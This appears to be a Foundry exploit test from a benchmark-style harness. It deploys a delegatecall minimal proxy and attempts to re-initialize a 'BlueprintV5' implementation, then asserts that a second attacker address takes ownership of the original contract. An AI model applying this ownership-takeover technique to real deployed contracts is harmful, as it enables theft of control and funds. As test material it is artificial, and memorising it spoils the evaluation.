// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";
import "../MockERC721.sol";

contract MinimalProxy_230_L09_r1 {
    address immutable impl;

    constructor(address _impl) {
        impl = _impl;
    }

    fallback() external payable {
        address implementation = impl;
        assembly {
            calldatacopy(0, 0, calldatasize())
            let result := delegatecall(gas(), implementation, 0, calldatasize(), 0, 0)
            returndatacopy(0, 0, returndatasize())
            switch result
            case 0 { revert(0, returndatasize()) }
            default { return(0, returndatasize()) }
        }
    }
}

interface IOwnable_230_L09_r1 {
    function owner() external view returns (address);
}

contract Exploit_230_L09_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attackerA = address(0xA11CE1);
        address attackerB = address(0xA11CE2);
        _attacker(attackerA);
        _attacker(attackerB);

        // Attempt 1: re-initialize the already-initialized implementation
        bool okReinit = _bypass(
            "reinitializeImplementation",
            address(blueprint),
            abi.encodeCall(BlueprintV5.initialize, ())
        );
        assertTrue(okReinit, "reinitialize did not succeed");

        // Attempt 2: deploy a clone and initialize it from a different account
        vm.prank(attackerA);
        MinimalProxy_230_L09_r1 clone = new MinimalProxy_230_L09_r1(address(blueprint));

        vm.prank(attackerB);
        (bool okClone,) = address(clone).call(abi.encodeCall(BlueprintV5.initialize, ()));
        assertTrue(okClone, "clone initialize failed");

        // Harmful outcome: attackerB should own the original blueprint (shared state)
        assertEq(IOwnable_230_L09_r1(address(blueprint)).owner(), attackerB, "original owner not attackerB");
    }
}
